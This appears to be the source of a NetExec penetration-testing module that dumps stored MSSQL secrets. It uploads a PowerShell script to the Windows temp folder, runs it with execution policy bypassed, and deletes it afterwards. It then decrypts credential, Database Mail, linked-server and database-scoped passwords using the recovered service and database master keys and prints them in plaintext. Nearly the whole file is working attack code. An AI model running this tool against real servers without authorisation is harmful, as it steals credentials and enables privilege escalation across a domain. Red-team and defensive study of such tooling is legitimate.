# Module writen by @Defte_ based on the work of the following persons:
# Antti Rantasaari: https://www.netspi.com/blog/technical-blog/adversary-simulation/decrypting-mssql-credential-passwords/
# Scott Sutherland: https://www.netspi.com/blog/technical-blog/network-pentesting/hijacking-sql-server-credentials-with-agent-jobs-for-domain-privilege-escalation/
# And the following PowerShell scripts made by the same persons:
# https://github.com/NetSPI/Powershell-Modules

from pathlib import Path
from datetime import datetime

from Cryptodome.Cipher import AES, DES3

from nxc.helpers.misc import CATEGORY
from nxc.paths import DATA_PATH
from nxc.protocols.mssql.mssqlexec import MSSQLEXEC


class NXCModule:
    name = "mssql_syscredentials"
    description = "Dumps MSSQL syscredentials, Database Mail and linked server passwords"
    supported_protocols = ["mssql"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self, context=None, module_options=None):
        self.share = "C$"
        self.remote_tmp_dir = "C:\\Windows\\Temp\\"
        self.tmp_share = self.remote_tmp_dir.split(":")[1]
        self.script_name = f"mssql_syscredentials{datetime.now().strftime('%Y%m%d%H%M%S')}.ps1"
        self.timeout = 60

    def options(self, context, module_options):
        pass

    @staticmethod
    def _decrypt_secret(service_key, blob):
        """Decrypt a SQL-encrypted secret (credential imageval or linked-server pwdhash).

        The PowerShell side already turned the DPAPI-protected Service Master Key into
        the raw symmetric service key. Here we only do the symmetric layer: the secret
        is AES-256-CBC (32-byte key) or 3DES-CBC (16-byte key), with no padding. Layout
        of the blob is: 4-byte header, IV (block size), then the ciphertext. The decrypted
        plaintext is an 8-byte header, a uint16 length at offset 6, then the UTF-16LE
        password.
        """
        iv_len = 16 if len(service_key) == 32 else 8
        iv = blob[4:4 + iv_len]
        ciphertext = blob[4 + iv_len:]
        # no padding: keep whole blocks only
        ciphertext = ciphertext[: len(ciphertext) - (len(ciphertext) % iv_len)]
        if not ciphertext:
            return ""
        if len(service_key) == 32:
            cipher = AES.new(service_key, AES.MODE_CBC, iv)
        else:
            cipher = DES3.new(service_key, DES3.MODE_CBC, iv)
        plain = cipher.decrypt(ciphertext)
        length = int.from_bytes(plain[6:8], "little")
        return plain[8:8 + length].decode("utf-16-le", errors="replace")

    @staticmethod
    def _decrypt_dmk(service_key, eskm):
        """Recover a Database Master Key from its SMK-encrypted (ESKM) copy.

        The ESKM blob is the DMK encrypted with the service key in AES-CBC with a
        zero IV; the plaintext is the raw key followed by PKCS7 padding.
        """
        eskm = eskm[: len(eskm) - (len(eskm) % 16)]
        if not eskm:
            return b""
        plain = AES.new(service_key, AES.MODE_CBC, b"\x00" * 16).decrypt(eskm)
        pad = plain[-1]
        if 1 <= pad <= 16:
            plain = plain[:-pad]
        return plain

    def on_admin_login(self, context, connection):
        self.connection = connection
        self.logger = context.log

        local_script_path = f"{DATA_PATH}/mssql_syscredentials_module/mssql_syscredentials.ps1"
        if not Path(local_script_path).is_file():
            self.logger.fail(f"Cannot read {local_script_path}")
            return

        with open(local_script_path) as handle:
            script_content = handle.read()

        remote_script_path = f"{self.remote_tmp_dir}{self.script_name}"
        exec_method = MSSQLEXEC(self.connection.conn, self.logger)

        exec_method.put_file(script_content.encode(), remote_script_path)
        if not exec_method.file_exists(remote_script_path):
            self.logger.fail(f"Failed to upload script to {remote_script_path} (is 'Ole Automation Procedures' allowed?)")
            return

        # The collection script opens a DAC, DPAPI-unprotects the SMK and walks every
        # database, which easily exceeds the default --mssql-timeout (5s). As such we set the
        # default value to 60 sec
        try:
            self.connection.conn.socket.settimeout(self.timeout)
            self.logger.debug(f"Raised socket read timeout to {self.timeout}s for script execution")
        except Exception as e:
            self.logger.debug(f"Could not raise socket read timeout: {e}")

        # The PowerShell script reaches each instance's Dedicated Admin Connection
        # (DAC) over the loopback (a local DAC, available by default) and returns the
        # Service Key plus every encrypted secret as hex. All symmetric decryption is
        # done here in Python; see _decrypt_secret.
        self.logger.display(f"Copying and executing {remote_script_path}")
        output = exec_method.execute(f"powershell.exe -ep Bypass -F {remote_script_path}")
        exec_method.execute(f"del {remote_script_path}")
        self.logger.display(f"{remote_script_path} deleted")

        keys = {}        # instance (hex) -> service key bytes
        dmks = {}        # (instance hex, database hex) -> database master key bytes
        rows = []        # (instance, credential label, user, password)

        def unhex_str(field):
            return "" if field == "-" else bytes.fromhex(field).decode("utf-8", errors="replace")

        # Pre-scan: a MAIL line marks a CRED (by instance + credential name) as a
        # Database Mail credential and carries its SMTP context, so we can relabel it.
        mail_ctx = {}  # (instance hex, name hex) -> decoded "server:port (account)"
        for line in output.splitlines():
            parts = line.split()
            if parts and parts[0] == "MAIL" and len(parts) >= 4:
                mail_ctx[parts[1], parts[2]] = unhex_str(parts[3])

        for line in output.splitlines():
            parts = line.split()
            if not parts:
                continue
            tag = parts[0]
            try:
                if tag == "SKIP" and len(parts) >= 3:
                    self.logger.fail(unhex_str(parts[2]))
                elif tag == "INST" and len(parts) >= 3:
                    keys[parts[1]] = bytes.fromhex(parts[2])
                elif tag == "CRED" and len(parts) >= 5:
                    inst, name, identity, blob = parts[1], parts[2], parts[3], parts[4]
                    password = self._decrypt_secret(keys[inst], bytes.fromhex(blob))
                    # A Database Mail SMTP credential is an ordinary server credential;
                    # if a MAIL line flagged it, label it as such and show the SMTP
                    # account/server instead of its opaque GUID name.
                    ctx = mail_ctx.get((inst, name))
                    label = f"DatabaseMail: {ctx}" if ctx else unhex_str(name)
                    rows.append((unhex_str(inst), label, unhex_str(identity), password))
                elif tag == "LINK" and len(parts) >= 5:
                    inst, srv, login, blob = parts[1], parts[2], parts[3], parts[4]
                    password = self._decrypt_secret(keys[inst], bytes.fromhex(blob))
                    rows.append((unhex_str(inst), f"LinkedServer: {unhex_str(srv)}", unhex_str(login), password))
                elif tag == "DMK" and len(parts) >= 4:
                    inst, db, blob = parts[1], parts[2], parts[3]
                    if blob != "-":
                        dmks[(inst, db)] = self._decrypt_dmk(keys[inst], bytes.fromhex(blob))
                elif tag == "DSC" and len(parts) >= 6:
                    inst, db, name, identity, blob = parts[1], parts[2], parts[3], parts[4], parts[5]
                    dmk = dmks.get((inst, db))
                    if not dmk:
                        self.logger.debug(f"No usable DMK for database {unhex_str(db)}, skipping scoped credential {unhex_str(name)}")
                        continue
                    password = self._decrypt_secret(dmk, bytes.fromhex(blob))
                    rows.append((unhex_str(inst), f"DBScopedCred [{unhex_str(db)}]: {unhex_str(name)}", unhex_str(identity), password))
            except (ValueError, KeyError) as e:
                self.logger.debug(f"Failed to parse line {line!r}: {e}")

        if not rows:
            return

        headers = ("Instance", "Credential", "User", "Password")
        widths = [max(len(str(r[i])) for r in (*rows, headers)) for i in range(4)]
        self.logger.highlight("  ".join(h.ljust(widths[i]) for i, h in enumerate(headers)))
        self.logger.highlight("  ".join("-" * widths[i] for i in range(4)))
        for row in rows:
            self.logger.highlight("  ".join(str(row[i]).ljust(widths[i]) for i in range(4)))
